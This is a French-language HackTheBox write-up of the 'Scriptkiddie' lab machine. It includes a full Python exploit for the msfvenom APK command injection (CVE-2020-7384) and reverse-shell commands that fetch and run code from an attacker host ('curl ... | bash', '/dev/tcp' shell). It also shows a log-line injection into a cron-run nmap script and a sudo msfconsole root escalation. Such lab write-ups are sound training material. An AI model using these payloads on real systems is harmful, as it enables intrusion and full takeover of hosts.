---
description: >-
  Scriptkiddie HackTheBox Easy Linux machine writeup covering Msfvenom exploitation [CVE-2020-7384] [RCE], abusing Logs + Cron Job [Command Injection / User Pivoting], and abusing Sudoers Privilege [Msfconsole privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Scriptkiddie HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/ScriptKiddie" %}

{% hint style="warning" %}
Skills:

* Msfvenom Exploitation \[CVE-2020-7384] \[RCE]
* Abusing Logs + Cron Job \[Command Injection / User Pivoting]
* Abusing Sudoers Privilege \[Msfconsole Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{F5894B00-D49B-4471-8274-D07A0CAA39A7}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (671).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.226 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{8D5BC40F-81C5-4A55-AE62-9FFF92E30A33}.png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,5000 10.10.10.226 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{63FFD126-57F4-483C-AD81-03E03F3F7123}.png" alt=""><figcaption></figcaption></figure>

## Port 5000 - Msfvenom APK TCI Exploitation

<figure><img src="../../../.gitbook/assets/image (672).png" alt=""><figcaption></figcaption></figure>

Nous identifions un service vulnérable exécuté sur le port 5000.

<figure><img src="../../../.gitbook/assets/image (673).png" alt=""><figcaption></figcaption></figure>

Nous effectuons une recherche de vulnérabilités associées :

```bash
searchsploit -m multiple/local/49491.py
```

Nous trouvons une injection potentielle via APK.

<figure><img src="../../../.gitbook/assets/{6011D19D-D3E5-4A76-8EA3-4C7A9DA18701}.png" alt="" width="557"><figcaption></figcaption></figure>

**Script d'exploit (msfvenom-exploit.py)**

```bash
python3 msfvenom-exploit.py
```

```python
#!/usr/bin/env python3
import subprocess
import tempfile
import os
from base64 import b64encode

# Change me
payload = 'ping 10.10.14.50'

# b64encode to avoid badchars (keytool is picky)
payload_b64 = b64encode(payload.encode()).decode()
dname = f"CN='|echo {payload_b64} | base64 -d | /bin/bash #"

print(f"[+] Manufacturing evil apkfile")
print(f"Payload: {payload}")
print(f"-dname: {dname}")
print()

tmpdir = tempfile.mkdtemp()
apk_file = os.path.join(tmpdir, "evil.apk")
empty_file = os.path.join(tmpdir, "empty")
keystore_file = os.path.join(tmpdir, "signing.keystore")
storepass = keypass = "password"
key_alias = "signing.key"

# Touch empty_file
open(empty_file, "w").close()

# Create apk_file
subprocess.check_call(["zip", "-j", apk_file, empty_file])
# Generate signing key with malicious -dname
subprocess.check_call(["keytool", "-genkey", "-keystore", keystore_file, "-alias", key_alias, "-storepass", storepass,
                       "-keypass", keypass, "-keyalg", "RSA", "-keysize", "2048", "-dname", dname])

# Sign APK using our malicious dname
subprocess.check_call(["jarsigner", "-sigalg", "SHA1withRSA", "-digestalg", "SHA1", "-keystore", keystore_file,
                       "-storepass", storepass, "-keypass", keypass, apk_file, key_alias])

print()
print(f"[+] Done! apkfile is at {apk_file}")
print(f"Do: msfvenom -x {apk_file} -p android/meterpreter/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -o /dev/null")
```

Le script génère un fichier temporaire contenant un APK malveillant.

<figure><img src="../../../.gitbook/assets/{F0E5A4A6-6373-4429-BC78-68958C379039}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{399AA1A0-CECE-4A7D-AA2C-FC76BF05143A}.png" alt=""><figcaption></figcaption></figure>

**Analyse des paquets ICMP**

Nous surveillons l'activité réseau pour détecter un retour :

```bash
tcpdump -i tun0 icmp -n
```

<figure><img src="../../../.gitbook/assets/image (674).png" alt=""><figcaption></figcaption></figure>

### **Exploitation RCE avec Msfvenom**

Nous modifions le payload pour établir une connexion inverse :

```bash
# Change me
payload = 'curl 10.10.14.50 | bash'
```

Nous créons un fichier `index.html` contenant :

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.50/443 0>&1
```

Nous lançons un serveur HTTP :

```bash
python3 -m http.server 80
```

Puis, nous écoutons la connexion sur le port 443 :

```bash
nc -nlvp 443
```

Une fois l'APK envoyé et exécuté sur la machine cible, nous obtenons un shell distant.

<figure><img src="../../../.gitbook/assets/image (675).png" alt=""><figcaption></figcaption></figure>

#### Nous améliorons notre terminal pour une meilleure interactivité :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (676).png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### Pivoting utilisateur pwn

Nous trouvons un script `scanlosers` dans le répertoire de l'utilisateur `pwn`:

```bash
#!/bin/bash

log=/home/kid/logs/hackers

cd /home/pwn/
cat $log | cut -d' ' -f3- | sort -u | while read ip; do
    sh -c "nmap --top-ports 10 -oN recon/${ip}.nmap ${ip} 2>&1 >/dev/null" &
done

if [[ $(wc -l < $log) -gt 0 ]]; then echo -n > $log; fi
```

Ce script traite des logs et exécute `nmap`, ce qui pourrait être exploité pour une élévation de privilèges.

<figure><img src="../../../.gitbook/assets/image (677).png" alt=""><figcaption></figcaption></figure>

L'idée est d'injecter une commande en profitant du filtrage par le troisième mot. On peut insérer un point-virgule `;` suivi d'une commande malveillante, comme un `curl` vers un serveur contrôlé par l'attaquant.

```bash
echo "[2024-03-05 20:20:20] 127.0.0.1; curl http://10.10.14.50 #" > /home/kid/logs/hackers
```

Cela entraîne une requête HTTP vers notre serveur.

<figure><img src="../../../.gitbook/assets/{CE799296-08D8-4265-9132-71F32702905E}.png" alt=""><figcaption></figcaption></figure>

On écoute sur notre machine avec :

```bash
nc -nlvp 443
```

Ensuite, on injecte une commande pour obtenir un shell distant :

```bash
echo "[2024-03-05 20:20:20] 127.0.0.1; curl http://10.10.14.50 | bash #" > /home/kid/logs/hackers
```

<figure><img src="../../../.gitbook/assets/{506BED82-C812-400F-9CC6-426008FF291E}.png" alt=""><figcaption></figcaption></figure>

### Sudo - Metasploit

On vérifie les permissions `sudo` :

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/{03C8AACD-67A2-4F59-8D25-34A880EE9ED6}.png" alt=""><figcaption></figcaption></figure>

On découvre que nous pouvons exécuter `Metasploit` en tant que `root` :

```bash
sudo /opt/metasploit-framework-6.0.9/msfconsole
```

<figure><img src="../../../.gitbook/assets/{3FC227BC-F9F4-45A6-A979-913A8C6AB152}.png" alt=""><figcaption></figcaption></figure>

Dans `msfconsole`, nous ouvrons une shell Ruby interactive :

```ruby
irb
```

Puis nous exécutons un shell Bash :

```ruby
system("/bin/bash")
```

Nous sommes maintenant `root` et pouvons lire le flag `root.txt` ! 🎉

<figure><img src="../../../.gitbook/assets/image (2907).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2909).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2908).png" alt="" width="563"><figcaption></figcaption></figure>
